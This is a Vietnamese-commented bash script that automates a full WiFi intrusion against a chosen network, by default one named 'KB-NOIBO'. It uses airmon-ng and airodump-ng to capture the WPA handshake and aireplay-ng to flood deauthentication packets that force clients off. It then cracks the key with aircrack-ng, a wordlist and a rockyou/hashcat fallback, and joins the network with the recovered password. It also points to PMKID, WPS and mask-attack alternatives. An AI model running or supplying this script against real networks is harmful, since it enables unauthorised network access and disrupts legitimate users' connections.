#!/usr/bin/env bash
# aircrack-ng end-to-end: capture → crack → connect
# Usage: sudo ./e2e-aircrack.sh [SSID] [iface] [phút_chờ]
set -euo pipefail

ROOT="$(cd "$(dirname "$0")" && pwd)"
# shellcheck source=lib/target.sh
source "$ROOT/lib/target.sh"

SSID="${1:-KB-NOIBO}"
IFACE="${2:-wlan0}"
WAIT_MIN="${3:-15}"
MON="${IFACE}mon"
PASS=""

mkdir -p "$ROOT/captures"

if [[ $EUID -ne 0 ]]; then
  echo "Chạy: sudo $0 [SSID] [iface] [phút_chờ]"
  exit 1
fi

target_set_paths "$SSID"
target_resolve "$SSID" "$IFACE"
target_build_wordlist

cleanup() {
  [[ -n "${DUMP_PID:-}" ]] && kill "$DUMP_PID" 2>/dev/null || true
  target_cleanup_monitor
}
trap cleanup EXIT

echo "=== [1/3] Bắt WPA handshake — $SSID (tối đa ${WAIT_MIN} phút) ==="
airmon-ng check kill
airmon-ng start "$IFACE"

rm -f "${CAP}"-*.cap "${CAP}"-*.csv "${CAP}"-*.kismet.* 2>/dev/null || true

echo "[*] Capture — BSSID $BSSID · kênh $CHANNEL"

airodump-ng "$MON" -c "$CHANNEL" --bssid "$BSSID" --ignore-negative-one -w "$CAP" \
  >/dev/null 2>&1 &
DUMP_PID=$!
sleep 10

end=$((SECONDS + WAIT_MIN * 60))
round=0
idle=0

while [[ $SECONDS -lt $end ]]; do
  LCAP=$(target_latest_cap)

  if ! kill -0 "$DUMP_PID" 2>/dev/null; then
    echo "[-] airodump crash — restart monitor + capture"
    target_restart_monitor || exit 1
    airodump-ng "$MON" -c "$CHANNEL" --bssid "$BSSID" --ignore-negative-one -w "$CAP" \
      >/dev/null 2>&1 &
    DUMP_PID=$!
    sleep 8
  fi

  if [[ -f "$LCAP" ]] && target_has_handshake "$LCAP"; then
    echo "[+] Handshake OK — $LCAP"
    break
  fi

  target_capture_stats

  if target_has_station; then
    idle=0
    round=$((round + 1))
    echo "[*] Deauth round $round — client online..."
    target_associated_clients | xargs -r echo "    clients:"
    if target_deauth_burst "$MON" "$BSSID" 15; then
      LCAP=$(target_latest_cap)
      echo "[+] Handshake OK — $LCAP"
      break
    fi
  else
    idle=$((idle + 1))
    echo "[.] Chưa có client associated..."
    if (( idle % 3 == 0 )); then
      aireplay-ng --ignore-negative-one -0 5 -a "$BSSID" "$MON" 2>/dev/null || true
      sleep 12
    else
      sleep 10
    fi
  fi
done

kill "$DUMP_PID" 2>/dev/null || true
wait "$DUMP_PID" 2>/dev/null || true
sleep 2
sync 2>/dev/null || true

LCAP=$(target_latest_cap)
if ! target_has_handshake "$LCAP"; then
  echo "[-] Không có handshake trên $SSID."
  target_capture_stats
  echo ""
  echo "    Nguyên nhân thường gặp:"
  echo "    • Không có client online trong ${WAIT_MIN} phút (#Data=0, client=0)"
  echo "    • AP bật PMF/802.11w → deauth không ép reconnect"
  echo "    • Card Intel inject yếu → thử USB WiFi ngoài"
  echo ""
  echo "    Thử lâu hơn: sudo ./capture-auto.sh '$SSID' 45"
  echo "    Cách khác: ./alt-vectors.sh '$SSID'"
  aircrack-ng "$LCAP" 2>&1 | grep -iE 'handshake|eapol|WPA' || true
  exit 1
fi

HS_BSSID=$(target_handshake_bssid "$LCAP")
[[ -n "$HS_BSSID" ]] && BSSID="$HS_BSSID" && echo "[*] Handshake AP: $BSSID"

echo "=== [2/3] Crack — $SSID ==="
CRACK_BSSID="${HS_BSSID:-$BSSID}"
aircrack-ng -w "$COMBINED" -b "$CRACK_BSSID" "$LCAP" 2>&1 | tee "$ROOT/captures/.crack-${CAP_SLUG}.log"

if grep -q 'KEY FOUND' "$ROOT/captures/.crack-${CAP_SLUG}.log"; then
  PASS=$(grep 'KEY FOUND' "$ROOT/captures/.crack-${CAP_SLUG}.log" | tail -1 | sed 's/.*\[\(.*\)\].*/\1/')
else
  echo "[*] Wordlist nhỏ không ra → thử rockyou (hashcat)..."
  ROCKLOG="$ROOT/captures/.crack-rockyou-${CAP_SLUG}.log"
  if "$ROOT/crack-rockyou.sh" "$SSID" 2>&1 | tee "$ROCKLOG"; then
    PASS=$(grep '^\[+\] Pass:' "$ROCKLOG" | tail -1 | sed 's/.*Pass: //')
  fi
  if [[ -z "${PASS:-}" ]]; then
    echo "[-] Rockyou cũng chưa crack được."
    echo "    Thử PMKID: sudo ./pmkid-capture.sh '$SSID'"
    echo "    Thử WPS:   sudo ./wps-scan.sh '$SSID'"
    echo "    Mask:      hashcat -m 22000 -a 3 captures/${CAP_SLUG}.hc22000 ?d?d?d?d?d?d?d?d"
    exit 1
  fi
fi

echo "=== [3/3] Kết nối $SSID — pass: $PASS ==="
cleanup
trap - EXIT
sleep 3
target_connect "$SSID" "$PASS" "$BSSID" "$IFACE"
echo "[+] XONG — $SSID connected."
